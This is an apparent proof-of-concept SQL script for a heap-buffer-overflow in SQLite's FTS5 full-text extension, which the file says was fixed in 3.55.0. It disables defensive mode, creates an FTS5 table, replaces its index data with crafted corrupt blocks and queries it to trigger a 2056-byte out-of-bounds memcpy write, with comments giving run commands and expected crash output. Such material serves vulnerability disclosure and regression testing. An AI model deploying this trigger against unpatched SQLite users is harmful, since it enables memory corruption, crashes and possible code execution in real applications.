-- fce5d43893 (2026-12-04, fixed in 3.55.0, absent from Apple April fork):
-- fts5PoslistFilterCallback writes past the output buffer (memcpy).
-- Build (3.53.0, shell):
--   sqlite3_353_pg f842.db < pocs/03_fts5_filter_2056_build.sql
--   sqlite3_353_exact_asan "file:f842.db?mode=ro" "SELECT rowid FROM t WHERE t MATCH 'c0 : a';"
-- Expected on 3.53.0 ASan: heap-buffer-overflow WRITE of size 2056, 0 bytes after a
--   4096-byte region, memcpy <- fts5PoslistFilterCallback <- fts5ChunkIterate ...
-- 3.54.0 (non-ASan): glibc abort "corrupted size vs prev_size".
-- 3.55.0: "fts5: corruption in table \"t\"" (fixed).
.dbconfig defensive off
CREATE VIRTUAL TABLE t USING fts5(c0, c1, detail=full);
INSERT INTO t(c0, c1) VALUES('a', 'x');
DELETE FROM t_idx;
DELETE FROM t_data;
INSERT INTO t_data(id, block) VALUES(10, X'0000000001010100012A0103');
INSERT INTO t_data(id, block) VALUES(5772436045825,
    X'00000400023061' || X'01BF70' ||
    unhex(replace(hex(zeroblob(1015)), '00', '80')) || X'04877C'
);
INSERT INTO t_data(id, block) VALUES(5772436045826,
    X'00000407' || unhex(replace(hex(zeroblob(1035)), '00', '80'))
);
INSERT INTO t_data(id, block) VALUES(5772436045827,
    X'00000803' || unhex(replace(hex(zeroblob(2055)), '00', '80'))
);
